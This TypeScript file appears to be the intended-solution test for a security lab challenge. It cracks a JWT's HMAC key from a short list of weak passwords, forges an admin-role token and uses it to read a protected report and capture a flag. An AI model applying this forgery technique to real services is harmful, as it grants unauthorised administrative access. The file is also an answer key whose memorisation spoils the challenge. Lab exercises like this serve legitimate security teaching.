import { createHmac } from 'node:crypto';
import { assert, type Ctx } from '../../cli/harness.ts';

export default async function intended(ctx: Ctx) {
  const c = await ctx.enter('u_student1');
  assert((await c.get('/workbench')).status === 200, 'workbench page renders');
  const token: string = (await c.post('/api/token', {})).json().token;
  const parts = token.split('.');
  const claims = JSON.parse(Buffer.from(parts[1]!, 'base64url').toString());
  const admin = Buffer.from(JSON.stringify({ ...claims, role: 'admin' })).toString('base64url');
  const words = [
    'password',
    'secret',
    'changeme',
    'sunshine',
    'dragon',
    'letmein',
    'monkey',
    'football',
    'qwerty',
    'welcome',
    'shadow',
    'master',
  ];
  const sig = (data: string, key: string) =>
    createHmac('sha256', key).update(data).digest('base64url');
  const key = words.find((w) => sig(parts[0] + '.' + parts[1], w) === parts[2]);
  assert(key, 'weak key recovered');
  const forged = parts[0] + '.' + admin + '.' + sig(parts[0] + '.' + admin, key);
  const r = await c.req('/api/admin/report', { headers: { authorization: 'Bearer ' + forged } });
  assert(r.status < 300, 'exploit response status ' + r.status);
  assert(
    r.text.includes(ctx.flag('u_student1')),
    'exploit must reveal this tenant flag: ' + r.text.slice(0, 200),
  );
}
